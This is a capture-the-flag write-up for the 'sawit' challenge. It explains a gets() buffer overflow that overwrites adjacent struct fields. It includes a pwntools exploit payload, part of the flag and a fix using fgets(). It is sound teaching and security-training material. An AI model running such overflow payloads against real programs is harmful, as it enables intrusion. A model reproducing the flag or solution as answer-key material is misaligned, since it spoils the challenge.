# sawit — writeup

> Spoilers. Flag: `CSC{Cuma_sawit_tiada_yang_lain...}` (full value in `challenge.yml`).

## The bug

```c
struct {
    char Kenapaada...sawit[1000];   // big buffer
    char gacorking[8];              // guard string
    int  sawit;                     // magic value
} data;

data.sawit = 0;
strcpy(data.gacorking, "SAWIT");

gets(data.Kenapaadarakyatdiantarakaudanaku...);   // <-- unbounded read

if (strcmp(data.gacorking, "SAWIT") != 0) exit(0);
if (data.sawit == 0x1337) win();
```

`gets()` reads an unbounded line into the 1000-byte buffer. The two members we
need to control sit immediately after it in memory:

```
offset    0 : char buf[1000]
offset 1000 : char gacorking[8]
offset 1008 : int  sawit
```

There's no return-address hijack here — `win()` is called from `main` once the
two checks pass. So this is a pure field-overwrite:

1. Fill the 1000-byte buffer.
2. Overwrite `gacorking` so it still compares equal to `"SAWIT"`. Since
   `strcmp` stops at the NUL, we write `"SAWIT\0"` and pad the rest of the 8
   bytes.
3. Overwrite `sawit` with `0x1337`.

## Exploit

```python
from pwn import *

io = remote("localhost", 50004)   # or process("./chall")

payload  = b"A" * 1000            # fill buffer
payload += b"SAWIT\x00"           # gacorking: keeps strcmp == 0
payload += b"AA"                  # pad to 8 bytes
payload += p32(0x1337)            # sawit == 0x1337

io.sendlineafter(b"HIDUP : ", payload)
io.interactive()
```

`win()` prints the flag.

## Note / fix

The whole thing is `gets()`. Replacing it with `fgets(buf, sizeof buf, stdin)`
kills the overflow. `-fstack-protector` wouldn't help on its own here because
the overwrite stays within the struct (no canary crossed), which is part of
what makes it a nice teaching example: the "vulnerable function" and the
"adjacent variable" lesson stands on its own.
